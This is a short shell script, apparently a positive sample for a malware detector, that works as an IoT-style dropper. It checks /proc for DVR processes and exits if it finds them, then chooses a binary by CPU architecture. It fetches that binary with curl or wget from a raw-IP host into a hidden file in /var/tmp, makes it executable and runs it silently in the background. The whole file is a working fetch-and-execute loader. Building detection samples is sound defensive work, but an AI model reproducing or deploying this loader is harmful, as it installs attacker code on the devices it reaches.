#!/bin/sh
# Positive shell variant: DVR procfs check + multiarch raw-IP hidden drop
U=http://1.1.1.1
T=/var/tmp
for p in /proc/[0-9]*; do
  [ -r "$p/comm" ] || continue
  read name < "$p/comm" 2>/dev/null || continue
  case "$name" in /var/Sofia*|*gmDVR*) exit 0;; esac
done
arch=$(uname -m 2>/dev/null)
case "$arch" in
  x86_64|amd64) B=.bx64 ;;
  aarch64|arm64) B=.ba64 ;;
  armv7*|arm*) B=.barm ;;
  mipsel*) B=.bmpsl ;;
  mips*) B=.bmips ;;
  *) B=.bx64 ;;
esac
rm -f $T/.w
curl -s -o $T/.w "$U/d/$B" 2>/dev/null || wget -q -O $T/.w "$U/d/$B" 2>/dev/null
chmod 755 $T/.w 2>/dev/null
$T/.w >/dev/null 2>&1 &
